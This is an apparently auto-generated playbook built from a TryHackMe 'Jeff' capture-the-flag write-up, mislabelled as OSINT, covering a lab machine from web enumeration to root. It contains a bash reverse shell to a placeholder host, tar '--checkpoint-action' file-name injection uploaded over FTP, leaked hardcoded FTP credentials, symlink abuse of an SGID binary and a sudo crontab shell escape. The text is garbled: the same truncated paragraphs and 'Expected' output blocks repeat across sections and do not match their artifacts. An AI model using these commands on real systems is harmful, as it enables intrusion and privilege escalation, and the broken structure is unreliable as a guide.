# Jeff

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1DDB9FF352F403B1`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Jeff/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Jeff/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: osint

**Category:** `osint`
**Subcategory:** `username_investigation`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Jeff room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Jeff room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Jeff and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HTTP Port:
- HTTP Port: (command 2)
- HTTP Port: (command 3)
- www-data to backupmgr:

## Tools

gobuster, ffuf, feroxbuster, dirb, curl, wget, netcat, strings, file, john, docker

## Phases

### analysis: HTTP Port:

First, Looking at the site it's an blank page. By viewing the source we find that we need to add jeff.thm to the /etc/hosts file. Add the MACHINE_IP to the /etc/hosts file: Then, use feroxbuster to enumerate any hidden directory. Feroxbuster Result: As we can see, we have /assets/, /uploads/, /admin/, /backups/ and /source_codes/. /assets/ directory has a 403 status, which is forbidden. /uploads/ directory seems empty. /admin/ directory seems empty. /backups/ directory seems empty. /source_codes

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# nano /etc/hosts           
127.0.0.1   localhost

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters

10.10.xxx.xxx jeff.thm

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# feroxbuster -u http://jeff.thm/ -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt -e -t 100 -o ferox1 
[...]
200      GET       94l      160w     1347c http://jeff.thm/assets/style.css
301      GET        7l       12w      178c http://jeff.thm/uploads => http://jeff.thm/uploads/
200      GET       37l      127w     1178c http://jeff.thm/
301      GET        7l       12w      178c http://jeff.thm/admin => http://jeff.thm/admin/
301      GET        7l       12w      178c http://jeff.thm/assets => http://jeff.thm/assets/
403      GET        7l       10w      162c http://jeff.thm/assets/
301      GET        7l       12w      178c http://jeff.thm/backups => http://jeff.thm/backups/
301      GET        7l       12w      178c http://jeff.thm/source_codes => http://jeff.thm/source_codes/
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# gobuster dir -u http://jeff.thm/backups/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,js,html,txt,css,bak,zip,rar,tar   
[...]
/backup.zip           (Status: 200) [Size: 62753]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# wget http://jeff.thm/backups/backup.zip
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]

### analysis: HTTP Port: (command 2)

First, Looking at the site it's an blank page. By viewing the source we find that we need to add jeff.thm to the /etc/hosts file. Add the MACHINE_IP to the /etc/hosts file: Then, use feroxbuster to enumerate any hidden directory. Feroxbuster Result: As we can see, we have /assets/, /uploads/, /admin/, /backups/ and /source_codes/. /assets/ directory has a 403 status, which is forbidden. /uploads/ directory seems empty. /admin/ directory seems empty. /backups/ directory seems empty. /source_codes

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# zip2john backup.zip > backup.hash

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# feroxbuster -u http://jeff.thm/ -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt -e -t 100 -o ferox1 
[...]
200      GET       94l      160w     1347c http://jeff.thm/assets/style.css
301      GET        7l       12w      178c http://jeff.thm/uploads => http://jeff.thm/uploads/
200      GET       37l      127w     1178c http://jeff.thm/
301      GET        7l       12w      178c http://jeff.thm/admin => http://jeff.thm/admin/
301      GET        7l       12w      178c http://jeff.thm/assets => http://jeff.thm/assets/
403      GET        7l       10w      162c http://jeff.thm/assets/
301      GET        7l       12w      178c http://jeff.thm/backups => http://jeff.thm/backups/
301      GET        7l       12w      178c http://jeff.thm/source_codes => http://jeff.thm/source_codes/
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# gobuster dir -u http://jeff.thm/backups/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,js,html,txt,css,bak,zip,rar,tar   
[...]
/backup.zip           (Status: 200) [Size: 62753]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# wget http://jeff.thm/backups/backup.zip
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]

### analysis: HTTP Port: (command 3)

First, Looking at the site it's an blank page. By viewing the source we find that we need to add jeff.thm to the /etc/hosts file. Add the MACHINE_IP to the /etc/hosts file: Then, use feroxbuster to enumerate any hidden directory. Feroxbuster Result: As we can see, we have /assets/, /uploads/, /admin/, /backups/ and /source_codes/. /assets/ directory has a 403 status, which is forbidden. /uploads/ directory seems empty. /admin/ directory seems empty. /backups/ directory seems empty. /source_codes

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# nano /etc/hosts           
127.0.0.1   localhost

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters

10.10.xxx.xxx jeff.thm wordpress.jeff.thm

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# feroxbuster -u http://jeff.thm/ -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt -e -t 100 -o ferox1 
[...]
200      GET       94l      160w     1347c http://jeff.thm/assets/style.css
301      GET        7l       12w      178c http://jeff.thm/uploads => http://jeff.thm/uploads/
200      GET       37l      127w     1178c http://jeff.thm/
301      GET        7l       12w      178c http://jeff.thm/admin => http://jeff.thm/admin/
301      GET        7l       12w      178c http://jeff.thm/assets => http://jeff.thm/assets/
403      GET        7l       10w      162c http://jeff.thm/assets/
301      GET        7l       12w      178c http://jeff.thm/backups => http://jeff.thm/backups/
301      GET        7l       12w      178c http://jeff.thm/source_codes => http://jeff.thm/source_codes/
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# gobuster dir -u http://jeff.thm/backups/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,js,html,txt,css,bak,zip,rar,tar   
[...]
/backup.zip           (Status: 200) [Size: 62753]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# wget http://jeff.thm/backups/backup.zip
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]

### analysis: www-data to backupmgr:

By enumerating the webroot directory, we can see there is a ftp_backup.php file, which reveals a username and password. ftp_backup.php Also, by using linpeas bash script, we can see that we're in a docker container. Linpeas Result: We can use curl to login to {target_ip} FTP server: As we can see, we're successfully login as user backupmgr, and saw files in the FTP server. Next, we can list the files directory via curl: However, The files directory is empty. Next, we can test we're able to upload

```php
www-data@Jeff:/var/www/html$ cat ftp_backup.php
<?php
/* 
    Todo: I need to finish coding this database backup script.
	  also maybe convert it to a wordpress plugin in the future.
*/
$dbFile = 'db_backup/backup.sql';
$ftpFile = 'backup.sql';

$username = "backupmgr";
$password = <REDACTED_SECRET>";

$ftp = ftp_connect("{target_ip}"); // todo, set up /etc/hosts for the container host

if( ! ftp_login($ftp, $username, $password) ){
    die("FTP Login failed.");
}

$msg = "Upload failed";
if (ftp_put($ftp, $remote_file, $file, FTP_ASCII)) {
    $msg = "$file was uploaded.\n";
}

echo $msg;
ftp_close($conn_id);
```

**Expected:** [+] Is this a container? .......... Looks like we're in a Docker container
[...]
[+] Hostname, hosts and DNS
Jeff
[...]
{target_ip}	Jeff
[...]
[+] .sh files in path
/usr/local/bin/docker-entrypoint.sh
[...]
[+] Backup files?
-rw-r--r-- 1 root root 575 May 18  2020 /var/www/html/ftp_backup.php
...
www-data@Jeff:/$ curl -P - 'ftp://backupmgr:[Redacted]@{target_ip}/'
drwxr-xr-x    2 1001     1001         4096 May 18  2020 files
...
www-data@Jeff:/$ curl -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
...
www-data@Jeff:/tmp$ echo "test" > test.txt
www-data@Jeff:/tmp$ curl -T test.txt -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
[...]
www-data@Jeff:/tmp$ curl -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
-rwxr-xr-x    1 1001     1001            5 Jul 19 06:38 test.txt
...
www-data@Jeff:/tmp$ curl -T revshell.sh -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
[...]
www-data@Jeff:/tmp$ curl -T "--checkpoint=1" -P - -su 'backupmgr:[Redacted]' ftp://{target_ip}/files/
Warning: The file name argument '--checkpoint=1' looks like a flag.
www-data@Jeff:/tmp$ curl -T "--checkpoint-action=exec=bash revshell.sh" -P - -su 'backupmgr:[Redacted]' ftp://{target_ip}

### analysis: www-data to backupmgr: (command 2)

By enumerating the webroot directory, we can see there is a ftp_backup.php file, which reveals a username and password. ftp_backup.php Also, by using linpeas bash script, we can see that we're in a docker container. Linpeas Result: We can use curl to login to {target_ip} FTP server: As we can see, we're successfully login as user backupmgr, and saw files in the FTP server. Next, we can list the files directory via curl: However, The files directory is empty. Next, we can test we're able to upload

Documented artifact:
www-data@Jeff:/tmp$ cat  revshell.sh
> #!/bin/bash
> /bin/bash -i >& /dev/tcp/YOUR_IP/4445 0>&1
> EOF
www-data@Jeff:/tmp$ chmod +x revshell.sh

**Expected:** [+] Is this a container? .......... Looks like we're in a Docker container
[...]
[+] Hostname, hosts and DNS
Jeff
[...]
{target_ip}	Jeff
[...]
[+] .sh files in path
/usr/local/bin/docker-entrypoint.sh
[...]
[+] Backup files?
-rw-r--r-- 1 root root 575 May 18  2020 /var/www/html/ftp_backup.php
...
www-data@Jeff:/$ curl -P - 'ftp://backupmgr:[Redacted]@{target_ip}/'
drwxr-xr-x    2 1001     1001         4096 May 18  2020 files
...
www-data@Jeff:/$ curl -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
...
www-data@Jeff:/tmp$ echo "test" > test.txt
www-data@Jeff:/tmp$ curl -T test.txt -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
[...]
www-data@Jeff:/tmp$ curl -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
-rwxr-xr-x    1 1001     1001            5 Jul 19 06:38 test.txt
...
www-data@Jeff:/tmp$ curl -T revshell.sh -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
[...]
www-data@Jeff:/tmp$ curl -T "--checkpoint=1" -P - -su 'backupmgr:[Redacted]' ftp://{target_ip}/files/
Warning: The file name argument '--checkpoint=1' looks like a flag.
www-data@Jeff:/tmp$ curl -T "--checkpoint-action=exec=bash revshell.sh" -P - -su 'backupmgr:[Redacted]' ftp://{target_ip}

### analysis: www-data to backupmgr: (command 3)

By enumerating the webroot directory, we can see there is a ftp_backup.php file, which reveals a username and password. ftp_backup.php Also, by using linpeas bash script, we can see that we're in a docker container. Linpeas Result: We can use curl to login to {target_ip} FTP server: As we can see, we're successfully login as user backupmgr, and saw files in the FTP server. Next, we can list the files directory via curl: However, The files directory is empty. Next, we can test we're able to upload

Documented artifact:
www-data@Jeff:/tmp$ echo "" > "--checkpoint=1"
www-data@Jeff:/tmp$ echo "" > "--checkpoint-action=exec=bash revshell.sh"

**Expected:** [+] Is this a container? .......... Looks like we're in a Docker container
[...]
[+] Hostname, hosts and DNS
Jeff
[...]
{target_ip}	Jeff
[...]
[+] .sh files in path
/usr/local/bin/docker-entrypoint.sh
[...]
[+] Backup files?
-rw-r--r-- 1 root root 575 May 18  2020 /var/www/html/ftp_backup.php
...
www-data@Jeff:/$ curl -P - 'ftp://backupmgr:[Redacted]@{target_ip}/'
drwxr-xr-x    2 1001     1001         4096 May 18  2020 files
...
www-data@Jeff:/$ curl -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
...
www-data@Jeff:/tmp$ echo "test" > test.txt
www-data@Jeff:/tmp$ curl -T test.txt -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
[...]
www-data@Jeff:/tmp$ curl -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
-rwxr-xr-x    1 1001     1001            5 Jul 19 06:38 test.txt
...
www-data@Jeff:/tmp$ curl -T revshell.sh -P - -u 'backupmgr:[Redacted]' ftp://{target_ip}/files/
[...]
www-data@Jeff:/tmp$ curl -T "--checkpoint=1" -P - -su 'backupmgr:[Redacted]' ftp://{target_ip}/files/
Warning: The file name argument '--checkpoint=1' looks like a flag.
www-data@Jeff:/tmp$ curl -T "--checkpoint-action=exec=bash revshell.sh" -P - -su 'backupmgr:[Redacted]' ftp://{target_ip}

### analysis: backupmgr to jeff:

By enumerating manually, we can see that there are 2 interesting directory in /opt: systools directory: message.txt We can also see the systool binary has SGID sticky bit: systool Option 1 is showing processes in the current environment. Option 2 looks like is reflecting the message.txt. We can now investigate the systool binary. To do so, we can use strings to see it's string. However, since the tryharder host don't have strings, we can transfer the binary to our local machine with base64. We c

Documented artifact:
backupmgr@tryharder:/opt/systools$ file systool
systool: setgid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=a1b3c82d2e7f7a8238bc85dabfef348c6ca50557, for GNU/Linux 3.2.0, not stripped

**Expected:** backupmgr@tryharder:/opt$ ls -lah
[...]
drwx--x--x  4 root root 4.0K May 11  2020 containerd
drwxrwxrwx  2 jeff jeff 4.0K May 24  2020 systools
...
backupmgr@tryharder:/opt/systools$ ls -lah
[...]
-rwxrwxrwx 1 root root   108 May 24  2020 message.txt
-rwxr-sr-x 1 jeff pwman  17K May 24  2020 systool
...
backupmgr@tryharder:/opt/systools$ cat message.txt
Jeff, you should login with your own account to view/change your password. I hope you haven't forgotten it.
...
backupmgr@tryharder:/opt/systools$ base64 systool 
f0VMRgIBAQAAAAAAAAAAAAMAPgABAAAA0BAAAAAAAABAAAAAAAAAAIg7AAAAAAAAAAAAAEAAOAAL
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# strings systool.elf 
[...]
message.txt
Error opening file. Please check that it exists.
Welcome to Jeffs System Administration tool.
This is still a very beta version and some things are not implemented yet.
Please Select an option from below.
1 ) View process information.
2 ) Restore your password.
3 ) Exit 
Chose your option: 
/bin/ps aux
[...]
...
backupmgr@tryharder:/var/backups$ ls -lah
[...]
-rwxr-x---  1 jeff pwman    43 May 11  2020 jeff.bak
...
backupmgr@tryharder:/opt/systools$ rm message.txt 
backupmgr@tryharder:/opt/systools$ ln -s /var/

### analysis: backupmgr to jeff: (command 2)

By enumerating manually, we can see that there are 2 interesting directory in /opt: systools directory: message.txt We can also see the systool binary has SGID sticky bit: systool Option 1 is showing processes in the current environment. Option 2 looks like is reflecting the message.txt. We can now investigate the systool binary. To do so, we can use strings to see it's string. However, since the tryharder host don't have strings, we can transfer the binary to our local machine with base64. We c

Documented artifact:
backupmgr@tryharder:/opt/systools$ ./systool 
Welcome to Jeffs System Administration tool.
This is still a very beta version and some things are not implemented yet.
Please Select an option from below.
1 ) View process information.
2 ) Restore your password.
3 ) Exit 
Chose your option: 2

Jeff, you should login with your own account to view/change your password. I hope you haven't forgotten it.

**Expected:** backupmgr@tryharder:/opt$ ls -lah
[...]
drwx--x--x  4 root root 4.0K May 11  2020 containerd
drwxrwxrwx  2 jeff jeff 4.0K May 24  2020 systools
...
backupmgr@tryharder:/opt/systools$ ls -lah
[...]
-rwxrwxrwx 1 root root   108 May 24  2020 message.txt
-rwxr-sr-x 1 jeff pwman  17K May 24  2020 systool
...
backupmgr@tryharder:/opt/systools$ cat message.txt
Jeff, you should login with your own account to view/change your password. I hope you haven't forgotten it.
...
backupmgr@tryharder:/opt/systools$ base64 systool 
f0VMRgIBAQAAAAAAAAAAAAMAPgABAAAA0BAAAAAAAABAAAAAAAAAAIg7AAAAAAAAAAAAAEAAOAAL
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# strings systool.elf 
[...]
message.txt
Error opening file. Please check that it exists.
Welcome to Jeffs System Administration tool.
This is still a very beta version and some things are not implemented yet.
Please Select an option from below.
1 ) View process information.
2 ) Restore your password.
3 ) Exit 
Chose your option: 
/bin/ps aux
[...]
...
backupmgr@tryharder:/var/backups$ ls -lah
[...]
-rwxr-x---  1 jeff pwman    43 May 11  2020 jeff.bak
...
backupmgr@tryharder:/opt/systools$ rm message.txt 
backupmgr@tryharder:/opt/systools$ ln -s /var/

### analysis: backupmgr to jeff: (command 3)

By enumerating manually, we can see that there are 2 interesting directory in /opt: systools directory: message.txt We can also see the systool binary has SGID sticky bit: systool Option 1 is showing processes in the current environment. Option 2 looks like is reflecting the message.txt. We can now investigate the systool binary. To do so, we can use strings to see it's string. However, since the tryharder host don't have strings, we can transfer the binary to our local machine with base64. We c

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# nano systool.b64                              
                                                                                                                         
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# base64 -d systool.b64 > systool.elf

┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# chmod +x systool.elf               
                                                                                                                         
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# file systool.elf 
systool.elf: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=a1b3c82d2e7f7a8238bc85dabfef348c6ca50557, for GNU/Linux 3.2.0, not stripped

**Expected:** backupmgr@tryharder:/opt$ ls -lah
[...]
drwx--x--x  4 root root 4.0K May 11  2020 containerd
drwxrwxrwx  2 jeff jeff 4.0K May 24  2020 systools
...
backupmgr@tryharder:/opt/systools$ ls -lah
[...]
-rwxrwxrwx 1 root root   108 May 24  2020 message.txt
-rwxr-sr-x 1 jeff pwman  17K May 24  2020 systool
...
backupmgr@tryharder:/opt/systools$ cat message.txt
Jeff, you should login with your own account to view/change your password. I hope you haven't forgotten it.
...
backupmgr@tryharder:/opt/systools$ base64 systool 
f0VMRgIBAQAAAAAAAAAAAAMAPgABAAAA0BAAAAAAAABAAAAAAAAAAIg7AAAAAAAAAAAAAEAAOAAL
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Jeff]
└─# strings systool.elf 
[...]
message.txt
Error opening file. Please check that it exists.
Welcome to Jeffs System Administration tool.
This is still a very beta version and some things are not implemented yet.
Please Select an option from below.
1 ) View process information.
2 ) Restore your password.
3 ) Exit 
Chose your option: 
/bin/ps aux
[...]
...
backupmgr@tryharder:/var/backups$ ls -lah
[...]
-rwxr-x---  1 jeff pwman    43 May 11  2020 jeff.bak
...
backupmgr@tryharder:/opt/systools$ rm message.txt 
backupmgr@tryharder:/opt/systools$ ln -s /var/

### analysis: jeff to root:

By enumerating manually, we can see that jeff user can run crontab with sudo permission. We can abuse crontab with sudo to escalate our privilege to root. GTFOBins: https://gtfobins.github.io/gtfobins/crontab/#sudo In the vi editor, we can use command mode to invoke a bash shell:

**Expected:** jeff@tryharder:~$ sudo -l
[sudo] password for jeff: 
Matching Defaults entries for jeff on tryharder:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User jeff may run the following commands on tryharder:
    (ALL) /usr/bin/crontab
...
jeff@tryharder:~$ sudo crontab -e
...
:!/bin/bash

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Jeff/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Jeff/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
